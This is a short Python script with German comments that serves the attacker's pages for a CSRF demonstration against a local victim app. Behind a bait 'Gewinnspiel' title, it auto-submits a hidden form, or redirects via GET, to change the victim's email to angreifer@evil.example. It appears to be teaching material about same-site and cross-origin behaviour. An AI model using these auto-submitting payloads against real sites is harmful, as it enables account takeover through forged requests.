"""Angreiferseite zur CSRF-Demo (nur gegen die lokale Opfer-App).

Start:  python3 angreifer.py [port] [opfer-port]
Aufruf ueber http://127.0.0.1:9000/...  -> andere Site als "localhost"
Aufruf ueber http://localhost:9000/...  -> gleiche Site, anderer Origin
"""
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 9000
OPFER = f"http://localhost:{sys.argv[2] if len(sys.argv) > 2 else 8000}"
SEITEN = {
    "/post": f"""<form action="{OPFER}/email" method="POST">
  <input type="hidden" name="email" value="angreifer@evil.example">
</form>
<script>document.forms[0].submit()</script>""",
    "/get": f"""<script>
  location = "{OPFER}/email?email=angreifer@evil.example"
</script>""",
}


class Angreifer(BaseHTTPRequestHandler):
    def do_GET(self):
        seite = SEITEN.get(self.path)
        self.send_response(200 if seite else 404)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(("<!doctype html><title>Gewinnspiel</title>" + (seite or "")).encode())

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    print(f"Angreiferseite: http://127.0.0.1:{PORT}/post und /get")
    ThreadingHTTPServer(("127.0.0.1", PORT), Angreifer).serve_forever()
